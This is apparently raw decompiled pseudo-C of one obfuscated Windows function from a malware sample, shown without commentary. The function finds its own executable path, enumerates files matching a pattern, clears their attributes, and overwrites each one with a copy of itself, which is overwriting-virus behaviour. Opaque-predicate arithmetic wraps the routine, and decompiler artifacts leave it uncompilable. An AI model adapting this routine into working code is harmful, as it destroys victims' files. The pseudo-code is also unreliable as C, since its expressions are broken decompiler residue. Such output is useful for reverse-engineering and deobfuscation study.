extern char g_6c2140;
extern char g_6f65b5;
extern char g_71a925;
extern char g_720ee0;
extern char g_73dca8;

int VM_1()
{
    int tmp_467;  // tmp #467
    unsigned int v0;  // [bp-0x3a0]
    int tmp_185;  // tmp #185
    int tmp_117;  // tmp #117
    unsigned int *v1;  // [bp-0x390]
    unsigned int *v2;  // [bp-0x38c]
    unsigned int v3;  // [bp-0x384]
    unsigned int v4;  // [bp-0x380], Other Possible Types: unsigned int *
    unsigned int v5;  // [bp-0x378]
    unsigned int v6;  // [bp-0x36c]
    unsigned int v7;  // [bp-0x368]
    unsigned int v8;  // [bp-0x364]
    char v9;  // [bp-0x360]
    char v10;  // [bp-0x35c]
    char v11;  // [bp-0x330]
    char v12;  // [bp-0x10c]
    unsigned int v13;  // [bp-0x8]
    unsigned int *v15;  // eax
    unsigned int v16;  // d
    unsigned int v17;  // id
    unsigned int v18;  // ac
    unsigned int *v19;  // esi
    unsigned int v20;  // d
    unsigned int v21;  // id
    unsigned int v22;  // ac
    unsigned int v23;  // eax
    unsigned int v27;  // eax

    v13 = 3141592654 ^ &v9;
    GetModuleFileNameW(NULL, &v12, 0x100);
    v15 = FindFirstFileW(&g_6c2140, &v10);
    v1 = v15;
    if (7300533 + ~((*((int *)(0x2c0000 + (-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 514 | 0x200000))) >> 6) & 4252732 | ~(-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 514 | 0x200000) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 514 | 0x200000))) >> 6)) & 4598996))) ^ (-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 2097666) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 2097666))) >> 6) & 4252732 | ~(-1 + ((64 & ~(-2070 & ([D] x86g_calculate_eflags_all(0xf<32>, (BitwiseNeg ((BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)) - 0x1<32>)), 0x0<32>, 0x0<32>) | 2097666) | 2069 & ([D] x86g_calculate_eflags_all(0x3<32>, (BitwiseNeg Load(addr=stack_base-912, size=4, endness=Iend_LE)), 0xffffffff<32>, 0x0<32>) | 2097666))) >> 6)) & 4598996) ^ 665345790) + 1 ^ 1970757148) == 7448869)
    {
        v8 = ~(&v9);
        v8 = ~(v13) | ~(v8);
        v6 = ~(v13);
        v7 = ~(v6) | ~(&v9);
        v8 = ~(v7) | ~(v8);
        tmp_467 = v8;
        v3 = tmp_467;
        security_check_cookie(v3);
        return 1;
    }
    SetFileAttributesW(&v11, 128);
    v3 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | 0x200000;
    while (true)
    {
        v0 = v3;
        v16 = (v0 >> 10 == 1 ? -1 : 1);
        v17 = (v0 >> 21 == 1 ? 1 : 0);
        v18 = (v0 >> 18 == 1 ? 1 : 0);
        v19 = v1;
        CopyFileW(&v12, &v11, 0);
        tmp_185 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 * 0x200000 & 0x200000 | v18 * 0x40000 & 0x40000;
        v20 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v16 & 0x400 | v17 << 21 & 0x200000 | v18 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
        v21 = (tmp_185 >> 21 == 1 ? 1 : 0);
        v22 = (tmp_185 >> 18 == 1 ? 1 : 0);
        v23 = FindNextFileW(v19, &v10);
        v5 = [D] x86g_calculate_eflags_all(0xf<32>, eax<4>, 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 * 0x200000 & 0x200000 | v22 * 0x40000 & 0x40000;
        v4 = v19;
        v3 = v23;
        if (7593128 + (!(__ROL__(*((int *)(2883580 + (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-900, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6) & 4654504 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-900, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6)) & 4236290))) ^ (-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-900, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6) & 4654504 | ~(-1 + ((64 & ([D] x86g_calculate_eflags_all(0xf<32>, Load(addr=stack_base-900, size=4, endness=Iend_LE), 0x0<32>, 0x0<32>) | 514 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000)) >> 6)) & 4236290), 2)) + 2029476103 << 3) != 7474912)
            break;
        tmp_117 = v4;
        v4 = v5;
        v2 = tmp_117;
        SetFileAttributesW(&v11, 128);
        v3 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (v4 >> 10 == 1 ? -1 : 1) & 0x400 | (v4 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (v4 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        v1 = v2;
    }
    v27 = security_check_cookie(3141592654);
    return v27;
}
